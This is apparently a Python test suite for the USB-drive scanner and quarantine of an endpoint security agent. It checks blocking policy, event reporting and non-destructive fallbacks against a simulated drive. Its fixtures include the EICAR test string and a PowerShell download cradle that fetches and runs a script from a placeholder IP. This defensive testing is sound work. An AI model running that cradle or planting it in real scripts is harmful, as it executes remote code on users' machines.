"""USB policy and the drive scan end to end, without a USB stick.

The drive here is a temporary folder. Everything except the drive enumeration
is the real code path: the real scanner, the real quarantine, the real event
handling, the real store. Only the "is this drive plugged in" call is Windows
specific, and that is exercised by `--devices` on the actual machine.
"""
from __future__ import annotations

import os
import sys
import tempfile
import unittest

ROOT = os.path.dirname(os.path.dirname(os.path.abspath(__file__)))
sys.path.insert(0, ROOT)

from thertix_agent import usb  # noqa: E402
from thertix_agent.quarantine import Quarantine  # noqa: E402
from thertix_agent.store import Store  # noqa: E402

EICAR = b"X5O!P%@AP[4\\PZX54(P^)7CC)7}$EICAR-STANDARD-ANTIVIRUS-TEST-FILE!$H+H*"
CRADLE_PS1 = b"$c = New-Object Net.WebClient\nIEX $c.DownloadString('http://198.51.100.9/a.ps1')\n"


class PlanBlockTest(unittest.TestCase):
    def test_malicious_is_quarantined_by_default(self) -> None:
        plan = usb.plan_block([{"path": "E:\\a.exe", "verdict": "malicious"}], {})
        self.assertEqual(plan[0]["action"], "quarantine")

    def test_suspicious_is_left_alone_by_default(self) -> None:
        plan = usb.plan_block([{"path": "E:\\b.ps1", "verdict": "suspicious"}], {})
        self.assertEqual(plan[0]["action"], "leave")

    def test_suspicious_can_be_blocked_on_request(self) -> None:
        cfg = {"usb": {"block_suspicious": True}}
        plan = usb.plan_block([{"path": "E:\\b.ps1", "verdict": "suspicious"}], cfg)
        self.assertEqual(plan[0]["action"], "quarantine")

    def test_blocking_can_be_switched_off(self) -> None:
        cfg = {"usb": {"block_malicious": False}}
        plan = usb.plan_block([{"path": "E:\\a.exe", "verdict": "malicious"}], cfg)
        self.assertEqual(plan[0]["action"], "leave")

    def test_drive_verdict(self) -> None:
        self.assertEqual(usb.drive_verdict(0, 0, 0), "allowed")
        self.assertEqual(usb.drive_verdict(0, 0, 2), "suspicious")
        self.assertEqual(usb.drive_verdict(1, 1, 0), "blocked")
        self.assertEqual(usb.drive_verdict(0, 1, 0), "blocked")


class DriveScanTest(unittest.TestCase):
    def setUp(self) -> None:
        self.tmp = tempfile.mkdtemp(prefix="sentinel-usb-")
        self.drive = os.path.join(self.tmp, "E")
        os.makedirs(os.path.join(self.drive, "photos"), exist_ok=True)
        with open(os.path.join(self.drive, "photos", "evil.ps1"), "wb") as fh:
            fh.write(CRADLE_PS1)
        with open(os.path.join(self.drive, "autorun.inf"), "w", encoding="utf-8") as fh:
            fh.write("[autorun]\nopen=setup.exe\n")
        with open(os.path.join(self.drive, "notes.txt"), "w", encoding="utf-8") as fh:
            fh.write("lecture notes, nothing to see\n")
        self.store = Store(os.path.join(self.tmp, "agent.db"))
        self.quarantine = Quarantine(os.path.join(self.tmp, "quarantine"), self.store)
        self.cfg = {
            "scanner": {"use_defender": False},
            "usb": {"block_malicious": True, "block_autorun": True, "max_files": 100, "max_seconds": 30},
        }
        self.detections = []
        self.guard = usb.UsbGuard(self.cfg, self.store, self.quarantine,
                                  on_findings=self.detections.extend)

    def tearDown(self) -> None:
        self.store.close()

    def test_scan_blocks_malicious_files_and_autorun(self) -> None:
        record = self.guard.scan_drive(self.drive, reason="test")
        self.assertEqual(record["verdict"], "blocked")
        blocked_paths = [item["path"].replace("\\", "/").lower() for item in record["blocked"]]
        self.assertTrue(any(p.endswith("evil.ps1") for p in blocked_paths))
        self.assertTrue(any(p.endswith("autorun.inf") for p in blocked_paths))
        # the threats are no longer on the drive
        self.assertFalse(os.path.exists(os.path.join(self.drive, "photos", "evil.ps1")))
        self.assertFalse(os.path.exists(os.path.join(self.drive, "autorun.inf")))
        # and the harmless file is untouched
        self.assertTrue(os.path.exists(os.path.join(self.drive, "notes.txt")))
        # quarantine kept the bytes, nothing was deleted
        items = self.quarantine.list()
        self.assertEqual(len(items), 2)
        for item in items:
            self.assertTrue(os.path.exists(item["quarantine_path"]))
        # a marker explains what happened on the stick itself
        self.assertTrue(os.path.exists(os.path.join(self.drive, usb.MARKER_NAME)))

    def test_events_are_handed_to_the_agent(self) -> None:
        self.guard.scan_drive(self.drive, reason="test")
        rule_ids = [d.rule_id for d in self.detections]
        self.assertIn("client_file_threat", rule_ids)
        self.assertIn("usb_autorun", rule_ids, "autorun.inf is reported under its own rule")
        self.assertIn("usb_device_blocked", rule_ids)
        threats = [d for d in self.detections if d.rule_id == "client_file_threat"]
        self.assertTrue(any((t.file_path or "").endswith("evil.ps1") for t in threats))
        for threat in threats:
            self.assertEqual(threat.data["verdict"], "malicious")
            self.assertEqual(threat.data["device"], self.drive)

    def test_verdict_is_remembered_for_the_ui(self) -> None:
        self.guard.scan_drive(self.drive, reason="test")
        status = self.guard.status()
        self.assertEqual(len(status["drives"]), 1)
        self.assertEqual(status["drives"][0]["verdict"], "blocked")
        self.assertGreaterEqual(status["drives"][0]["files_scanned"], 1)

    def test_clean_drive_is_allowed(self) -> None:
        clean = os.path.join(self.tmp, "F")
        os.makedirs(clean, exist_ok=True)
        with open(os.path.join(clean, "notes.txt"), "w", encoding="utf-8") as fh:
            fh.write("nothing here\n")
        record = self.guard.scan_drive(clean, reason="test")
        self.assertEqual(record["verdict"], "allowed")
        self.assertEqual(record["blocked"], [])

    def test_quarantine_refusal_falls_back_to_rename(self) -> None:
        """If the file cannot be moved off the stick, it is renamed where it is."""

        class RefusingQuarantine:
            def quarantine_file(self, path, **kwargs):
                raise OSError("the drive refused the move")

        target = os.path.join(self.drive, "photos", "evil.ps1")
        original = self.guard.quarantine
        self.guard.quarantine = RefusingQuarantine()
        try:
            outcome = self.guard._block_file(target, "test")
        finally:
            self.guard.quarantine = original
        self.assertTrue(outcome["blocked"])
        self.assertEqual(outcome["method"], "renamed in place")
        self.assertFalse(os.path.exists(target))
        self.assertTrue(os.path.exists(target + ".sentinel-blocked"))

    def test_nothing_is_deleted_when_the_file_cannot_be_blocked_at_all(self) -> None:
        class RefusingQuarantine:
            def quarantine_file(self, path, **kwargs):
                raise OSError("no")

        target = os.path.join(self.drive, "photos", "evil.ps1")
        original = self.guard.quarantine
        self.guard.quarantine = RefusingQuarantine()
        os.chmod(os.path.dirname(target), 0o500)
        try:
            outcome = self.guard._block_file(target, "test")
        finally:
            os.chmod(os.path.dirname(target), 0o700)
            self.guard.quarantine = original
        self.assertFalse(outcome["blocked"])
        self.assertTrue(os.path.exists(target))  # reported honestly, not silently deleted


if __name__ == "__main__":
    unittest.main()
